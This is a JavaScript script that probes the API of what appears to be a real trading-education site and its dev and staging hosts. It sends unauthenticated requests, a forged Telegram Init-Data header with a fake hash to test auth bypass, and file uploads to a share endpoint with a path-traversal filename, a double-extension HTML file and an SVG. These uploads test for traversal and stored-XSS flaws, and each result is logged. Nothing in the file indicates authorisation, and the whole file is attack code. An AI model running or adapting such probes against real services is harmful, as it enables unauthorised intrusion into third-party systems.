const B='https://academy.storm.tg';
const UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36';
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
async function req(tag,m,url,body,headers){
 try{
  const h=Object.assign({'user-agent':UA,'accept':'application/json'},headers||{});
  if(body&&!(body instanceof FormData))h['content-type']='application/json';
  const r=await fetch(url,{method:m,headers:h,body:body instanceof FormData?body:(body?JSON.stringify(body):undefined),redirect:'manual'});
  const t=await r.text();
  console.log('PROBE',tag,m,url,'STATUS',r.status,'LOC',r.headers.get('location')||'-','LEN',t.length,'BODY',t.slice(0,400).replace(/\n/g,' '));
  return {r,t};
 }catch(e){console.log('PROBE',tag,m,url,'ERR',String(e).slice(0,160));return null;}
}
async function share(tag,content,filename,type){
 try{
  const fd=new FormData(); fd.append('file', new Blob([content],{type:type||'text/plain'}), filename);
  const r=await fetch(B+'/api/v1/share',{method:'POST',headers:{'user-agent':UA},body:fd,redirect:'manual'});
  const t=await r.text();
  console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,400).replace(/\n/g,' '));
 }catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,160));}
}
(async()=>{
 const e=await req('egress','GET','https://ifconfig.me'); await sleep(2000);
 await req('courses','GET',B+'/api/v1/courses'); await sleep(2500);
 await req('courses_slash','GET',B+'/api/v1/courses/'); await sleep(2500);
 await req('tonproof_payload','GET',B+'/api/v1/ton-proof/payload'); await sleep(2500);
 await req('profile_noauth','GET',B+'/api/v1/profile'); await sleep(2500);
 await req('profile_fakeinit','GET',B+'/api/v1/profile',null,{'Init-Data':'user=%7B%22id%22%3A1%7D&hash=deadbeef'}); await sleep(2500);
 await req('lesson1','GET',B+'/api/v1/lessons/1'); await sleep(2500);
 await req('step_post','POST',B+'/api/v1/step',{stepId:1,elementId:1,data:{}}); await sleep(2500);
 await req('poll','GET',B+'/api/v1/step/1/poll/1'); await sleep(2500);
 await req('tonconnect','POST',B+'/api/v1/ton-proof/connect',{}); await sleep(2500);
 await share('share_txt','kuro-ping\n','kuro-ping.txt','text/plain'); await sleep(2500);
 await share('share_traversal','kuro-ping\n','../kuro-ping.txt','text/plain'); await sleep(2500);
 await share('share_dblpng','kuro-ping\n','kuro-ping.png.html','text/plain'); await sleep(2500);
 await share('share_svg','<svg xmlns="http://www.w3.org/2000/svg"><text>x</text></svg>','kuro-ping.svg','image/svg+xml'); await sleep(2500);
 await req('dev_courses','GET','https://academy.dev.stormtrade.dev/api/v1/courses'); await sleep(2500);
 await req('stage_courses','GET','https://academy.stage.stormtrade.dev/api/v1/courses');
})();
